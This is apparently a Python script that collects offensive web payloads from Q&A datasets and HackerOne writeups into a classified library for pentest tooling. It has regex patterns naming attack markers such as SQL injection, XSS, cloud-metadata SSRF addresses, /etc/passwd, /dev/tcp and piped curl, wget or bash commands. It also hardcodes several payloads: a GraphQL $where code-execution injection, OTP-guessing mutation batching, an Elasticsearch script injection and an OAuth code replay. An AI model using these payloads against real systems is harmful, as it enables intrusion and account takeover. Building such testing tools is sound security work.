#!/usr/bin/env python3
"""Additional offline payload enrichment from security_audit_qa, instruct-v13,
HF disclosed writeups, and the H1 report indexes.

Focus: real payload/request shapes for pentest/red-team work, not general Q&A
or defensive-code snippets. Everything is local-only; no target traffic.
"""
from __future__ import annotations

import hashlib
import json
import re
import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts"))
from ingest_v13 import (  # noqa: E402
    _catalog_from_cards, _expected_signal, _verify_for, _merge,
    update_web2_manifest, write_outputs,
)

PACKS_ROOT = ROOT / "src" / "lasr" / "data" / "packs"
PAYLOAD_DIR = PACKS_ROOT / "payloads"
WEB2_DIR = PACKS_ROOT / "lasr-web2"
MANIFEST_PATH = PACKS_ROOT / "manifest.json"
CODE_FENCE = re.compile(r"```[^\n]*\n(.*?)```", re.S)
NOISE_Q = re.compile(
    r"(solidity|smart contract|AI project manager|coding assistant|NextAuth|"
    r"Prisma|build an AI|commit message|audit.*solidity|review.*solidity)", re.I)
CODE_NOISE = re.compile(
    r"(import\s+\w+|from\s+[\w.]+\s+import|\bclass\s+\w+|\bdef\s+\w+|"
    r"\bfunction\s+\w+|\bpublic\s+class|\bpackage\s+\w+|using\s+System|"
    r"SECURE CODE|secure code)", re.I)
ATTACK = re.compile(
    r"(?:' OR '1'='1|--|UNION SELECT|<!ENTITY|\$\{|__schema|__type\(|__typename|"
    r"169\.254|2852039166|0x[0-9a-f]{6,}|2130706433|0177\.|\.\./|%2e|"
    r"<script|<svg|<img|javascript:|\$ne|\$where|\$regex|redirect_uri|"
    r"php://|file://|__proto__|constructor\.prototype|Transfer-Encoding|"
    r"[;&|`]\s*(?:id|whoami|cat|ls|curl|wget|python|bash)\b|"
    r"\{\{[^\n]{1,160}\}\})", re.I)
Q_ATTACK = re.compile(
    r"(red.?team|pentest|poc\b|proof of concept|payload|exploit|bypass|ssrf|"
    r"csrf|idor|xxe|ssti|sql injection|sqli|nosql injection|prototype pollution|"
    r"path traversal|directory traversal|smuggling|reverse shell|deserialization|"
    r"upload|admin functions|GraphQL|auth.?bypass|validat|deserialize|"
    r"handle file uploads|serialize)", re.I)
CLASS_ORDER = (
    "prototype_pollution", "xxe", "graphql", "smuggling", "nosql", "ssti",
    "xss", "ssrf", "open_redirect", "lfi", "upload", "deserialization",
    "auth", "idor", "business_logic", "sqli", "csrf", "other",
)


BLOCK_JUNK_RE = re.compile(
    r"(?:┌──|└─\$|tshark\s+-r\b|pic[oO]CTF|picoCTF|\[[^\]]+\]\((?:images?/|"
    r"https?://)|\bimport\b|\bfmt\.(?:Fprintf|Sprintf)|"
    r"\binterface\s+User\b|\bfunction\s+\w+\s*\(|"
    r"\bnamespace\s+\w+|/usr/share/(?:zoneinfo|dict|fonts)|"
    r"\bpayload\s*:)", re.I)


def _classify(code: str, q: str = "") -> str:
    low = code.lower()
    # XML beats URL-bearing substrings inside it.
    if "<!entity" in low or "<!doctype" in low:
        return "xxe"
    if "__proto__" in low or "constructor.prototype" in low:
        return "prototype_pollution"
    if "transfer-encoding" in low or "content-length" in low or "cl.te" in low or "te.cl" in low or "h2c" in low:
        return "smuggling"
    if "$ne" in low or "$where" in low or "$regex" in low:
        return "nosql"
    if "__schema" in low or "__typename" in low or ("graphql" in low and "query" in low):
        return "graphql"
    if re.search(r"(?:' or '1'='1|union select|select .{0,80} from |[1']=[1'])", code, re.I):
        return "sqli"
    if "<script" in low or "<svg" in low or "<img" in low or "javascript:" in low or "alert(" in low:
        return "xss"
    if "169.254" in low or "metadata.google.internal" in low or "2130706433" in low or "2852039166" in low or "::ffff:" in low or re.search(r"http://0x[0-9a-f.]+", low) or "ssrf" in q.lower():
        return "ssrf"
    if "redirect_uri" in low or "oauth/token" in low or "authorization code" in low or "next=" in low:
        return "auth"
    if any(marker in low for marker in ("redirect", "location:", "url=")):
        return "open_redirect"
    if any(marker in low for marker in ("{{", "{%", "smarty", "groovy", "ognl", "freemarker", "velocity", "t(java", "jinja2")):
        return "ssti"
    if "/dev/tcp/" in low or "reverse shell" in low or "_$$nd_func$$_" in low or "ysoserial" in low or "objectinputstream" in low or "pickle" in low:
        return "deserialization"
    if "upload" in q.lower() or "shell.php" in low or ".jsp" in low:
        return "upload"
    if "../" in code or "php://filter" in low or "file://" in low or "%2e" in low or "/etc/passwd" in low or "/etc/shadow" in low or "dir traversal" in low:
        return "lfi"
    if "id=" in low or "userid" in low or "/api/users/" in low or "/profile/" in low:
        return "idor"
    if "csrf" in q.lower():
        return "csrf"
    if "quantity" in low or "price" in low or "amount" in low or "discount" in low:
        return "business_logic"
    return "other"


def _context_for_class(cls: str) -> str:
    return {
        "ssrf": "SSRF metadata/internal-host obfuscation",
        "lfi": "path traversal / LFI",
        "graphql": "GraphQL query-mutation / operator abuse",
        "xxe": "XML external entity read"
        ,
        "proto_pollution": "prototype pollution JSON merge",
        "smuggling": "HTTP request smuggling framing",
        "nosql": "NoSQL operator injection",
        "ssti": "template engine expression",
        "xss": "HTML/script reflection",
        "open_redirect": "redirect URL validation bypass",
        "upload": "file upload / archive traversal",
        "deserialization": "unsafe deserialization / object gadgets",
        "auth": "authentication and OAuth flow",
        "idor": "object-reference authorization",
        "business_logic": "business-rule / quantity-price abuse",
        "sqli": "SQL injection error/boolean/union",
        "csrf": "CSRF state change",
        "other": "web offensive payload",
    }.get(cls, "web offensive payload")


def _card(cls: str, payload: str, source: str, ctx: str | None = None,
          tech: str = "generic", url: str = "") -> dict[str, str]:
    return {
        "bug_class": cls if cls in CLASS_ORDER[-5:] else cls,
        "context": ctx or _context_for_class(cls
            if cls != "prototype_pollution" else "prototype_pollution"),
        "tech": tech,
        "waf": "none",
        "payload": payload,
        "encoding": "json" if payload.lstrip().startswith(("{", "[")) else "none",
        "expected_signal": _expected_signal(cls),
        "verify": _verify_for(cls),
        "source": source,
        "url": url,
    }


def _clean_block(block: str) -> str:
    lines = [l.rstrip() for l in block.splitlines()]
    return "\n".join(lines).strip()


def extract_qa(path: str | Path) -> dict[str, list[dict[str, str]]]:
    cards: dict[str, list[dict[str, str]]] = {}
    if not Path(path).exists():
        return cards
    for line in Path(path).open(encoding="utf-8"):
        try:
            rec = json.loads(line)
        except json.JSONDecodeError:
            continue
        q = str(rec.get("prompt") or "")
        c = str(rec.get("completion") or "")
        if noise := NOISE_Q.search(q):
            continue
        if not Q_ATTACK.search(q):
            continue
        for block in CODE_FENCE.findall(c):
            block = _clean_block(block)
            if not (10 <= len(block) <= 1600) or CODE_NOISE.search(block):
                continue
            if BLOCK_JUNK_RE.search(block):
                continue
            if not ATTACK.search(block):
                continue
            cls = _classify(block, q)
            if cls == "other":
                continue
            cards.setdefault(cls, []).append(_card(cls, block, "security_audit_qa"))
    return cards


def extract_instruct(path: str | Path) -> dict[str, list[dict[str, str]]]:
    """v13-instruct methodology payloads (Smarty, Hetzner/GCP metadata, ssti, ...)."""
    cards: dict[str, list[dict[str, str]]] = {}
    if not Path(path).exists():
        return cards
    for line in Path(path).open(encoding="utf-8"):
        try:
            rec = json.loads(line)
        except json.JSONDecodeError:
            continue
        if rec.get("category") != "web2_offensive_methodology":
            continue
        q = str(rec.get("prompt") or "").lower()
        if not any(k in q for k in ("payload", "exploit", "authorized pentest", "bug bounty", "offensive", "hunt", "kit", "methodology")):
            continue
        code = str(rec.get("completion") or "")
        for block in CODE_FENCE.findall(code):
            block = _clean_block(block)
            if not (8 <= len(block) <= 1800) or CODE_NOISE.search(block):
                continue
            if BLOCK_JUNK_RE.search(block):
                continue
            if not ATTACK.search(block):
                continue
            cls = _classify(block, q)
            if cls == "other":
                continue
            tech = "generic"
            for needle, techname in (("smarty", "smarty"), ("jinja", "jinja2"),
                                     ("twig", "twig"), ("groovy", "groovy"),
                                     ("hetzner", "hetzner-cloud"),
                                     ("google cloud", "gcp"),
                                     ("velocity", "velocity"),
                                     ("freemarker", "freemarker")):
                if needle in q:
                    tech = techname
                    break
            cards.setdefault(cls, []).append(_card(cls, block, "v13-instruct", tech=tech))
    return cards


_DOC_CLASS_HINTS = (
    ("ssrf", re.compile(r"\bssrf\b|169\.254\.169\.254|metadata\.google\.internal", re.I)),
    ("graphql", re.compile(r"\bgraphql\b|__schema|__typename", re.I)),
    ("nosql", re.compile(r"\$where|\$ne|nosql", re.I)),
    ("ssti", re.compile(r"\bssti\b|template injection|twig|jinja2|smarty", re.I)),
    ("xxe", re.compile(r"<!ENTITY|xml external entity|\bxxe\b", re.I)),
    ("upload", re.compile(r"zip slip|file upload|webshell|web shell", re.I)),
    ("smuggling", re.compile(r"request smuggling|CL\.TE|TE\.CL|TE\.TE|h2c", re.I)),
    ("lfi", re.compile(r"path traversal|directory traversal|\.\./", re.I)),
    ("sqli", re.compile(r"sql injection|\bsqli\b|union select", re.I)),
    ("idor", re.compile(r"\bidor\b|insecure direct object", re.I)),
    ("oauth", re.compile(r"oauth|redirect_uri|authorization code", re.I)),
    ("deserialization", re.compile(r"deserialization|unsafe reflection|pickle|pyyaml", re.I)),
)

# Marker inside code that must be visible to keep a block as a *payload*.
_PAYLOAD_MARK = re.compile(
    r"(?:__schema|__typename|\$ne|\$where|\$regex|<!ENTITY|<!DOCTYPE|"
    r"\.\./|%2e|php://|file://|169\.254|metadata\.google\.internal|"
    r"2130706433|2852039166|<script|<svg|<img|javascript:|"
    r"union select|'' OR ''|' OR '1'='1|\$\{|__proto__|constructor\.prototype|"
    r"\{\{[^\n]{1,160}\}\}|\$[a-z][a-z_]*\s*\(\$|/dev/tcp/|ysoserial|"
    r"Transfer-Encoding|Content-Length)", re.I)


def extract_hf_text(path: str | Path, *, max_per_doc: int = 1) -> dict[str, list[dict[str, str]]]:
    cards: dict[str, list[dict[str, str]]] = {}
    if not Path(path).exists():
        return cards
    for line in Path(path).open(encoding="utf-8"):
        try:
            row = json.loads(line)
        except json.JSONDecodeError:
            continue
        did = str(row.get("id") or "")
        md = str(row.get("md") or "")
        if len(md) < 600 or not any(rx.search(md[:20_000]) for _, rx in _DOC_CLASS_HINTS):
            continue
        cls = ""
        for name, rx in _DOC_CLASS_HINTS:
            if rx.search(md[:20_000]):
                cls = name
                break
        if not cls or cls == "oauth":
            cls = "auth" if cls == "oauth" else cls
        picked = 0
        for block in CODE_FENCE.findall(md):
            block = _clean_block(block)
            if not (20 <= len(block) <= 1800) or CODE_NOISE.search(block):
                continue
            if BLOCK_JUNK_RE.search(block):
                continue
            if not _PAYLOAD_MARK.search(block):
                continue
            # token/secret-bearing curl headers are not valid payload references
            if re.search(r"(?:eyJ[A-Za-z0-9_-]+\.|bearer\s+[A-Za-z0-9._-]{16,})", block):
                continue
            cls2 = _classify(block, cls) if block else cls
            if cls2 in ("other", cls):
                cls2 = cls if cls != "other" else cls2
            cards.setdefault(cls2, []).append(_card(
                cls2, block, source=f"h1kg:{did}",
                url=(f"https://hackerone.com/reports/{did}"
                     if did.isdigit() else "")))
            picked += 1
            if picked >= max_per_doc:
                break
    return cards




def disclosed_cards() -> dict[str, list[dict[str, str]]]:
    """High-value payload shapes from disclosed H1 reports (metadata only)."""
    return {
        "graphql": [
            _card(
                "graphql",
                '{"query":"query($f:JSON){expandScopes(scopes:[\"assume:anonymous\"],filter:$f)}","variables":{"f":{"$where":"(function(){throw new Error(\"RCE_\"+(6*7)+\"_\"+(typeof process))})()"}}}',
                source="h1:3782701",
                ctx="GraphQL sift filter $where -> JS new Function",
                tech="node",
                url="https://hackerone.com/reports/3782701"),
            _card(
                "graphql",
                'mutation VerifyAccountRecoveryPhoneNumberMutations($verification_code:String!,$otp_code:String){verify1:verifyAccountRecoveryPhoneNumber(input:{verification_code:$verification_code,otp_code:$otp_code}){__typename} verify2:verifyAccountRecoveryPhoneNumber(input:{verification_code:$verification_code,otp_code:$otp_code}){__typename} verify3:verifyAccountRecoveryPhoneNumber(input:{verification_code:$verification_code,otp_code:$otp_code}){__typename}}',
                source="h1:3287208",
                ctx="GraphQL expensive mutation aliasing",
                tech="node",
                url="https://hackerone.com/reports/3287208"),
            _card(
                "graphql",
                '{"query":"query($sq:String){search(index:NotificationsIndex,query_string:\"*\",sort_query:$sq,size:5){edges{cursor node{id}}}}","variables":{"sq":"[{\"_script\":{\"type\":\"number\",\"script\":{\"source\":\"doc[\\\"_seq_no\\\"].value\",\"lang\":\"painless\"},\"order\":\"asc\"}}]"}}',
                source="h1:3694007",
                ctx="Elasticsearch Painless scripted GraphQL sort_query",
                tech="elasticsearch",
                url="https://hackerone.com/reports/3694007"),
        ],
        "auth": [
            _card(
                "auth",
                "POST /login/oauth/token { grant_type:authorization_code, code:CODE_HERE, redirect_uri:REDIRECT_URI_HERE }  (exchange same CODE_HERE twice)",
                source="h1:3734676",
                ctx="OAuth2 authorization code replay",
                tech="generic",
                url="https://hackerone.com/reports/3734676"),
        ],
    }

def enrich() -> dict[str, Any]:
    merged: dict[str, list[dict[str, str]]] = {}
    for group in (extract_qa("/home/amen/Downloads/security_audit_qa.jsonl"),
                  extract_instruct(ROOT / "artifacts" / "datasets-v13" / "lasr-web2-instruct-v13.jsonl"),
                  extract_hf_text("/tmp/h1kg-text.jsonl")):
        for cls, cards in group.items():
            existing = merged.get(cls, [])
            if cls in merged:
                merged[cls] = _merge(existing, cards)
            else:
                merged[cls] = cards
    for cls, cards in disclosed_cards().items():
        if cls in merged:
            merged[cls] = _merge(merged[cls], cards)
        else:
            merged[cls] = cards
    stats = write_outputs(merged)
    stats["new_cards_sources"] = {
        "security_audit_qa": sum(len(v) for v in extract_qa(
            "/home/amen/Downloads/security_audit_qa.jsonl").values()),
        "instruct": sum(len(v) for v in extract_instruct(
            ROOT / "artifacts" / "datasets-v13" / "lasr-web2-instruct-v13.jsonl").values()),
        "hf_text": sum(len(v) for v in extract_hf_text("/tmp/h1kg-text.jsonl").values()),
    }
    stats["by_class"] = {k: len(v) for k, v in sorted(merged.items())}
    return stats


if __name__ == "__main__":
    print(json.dumps(enrich(), indent=2, sort_keys=True))
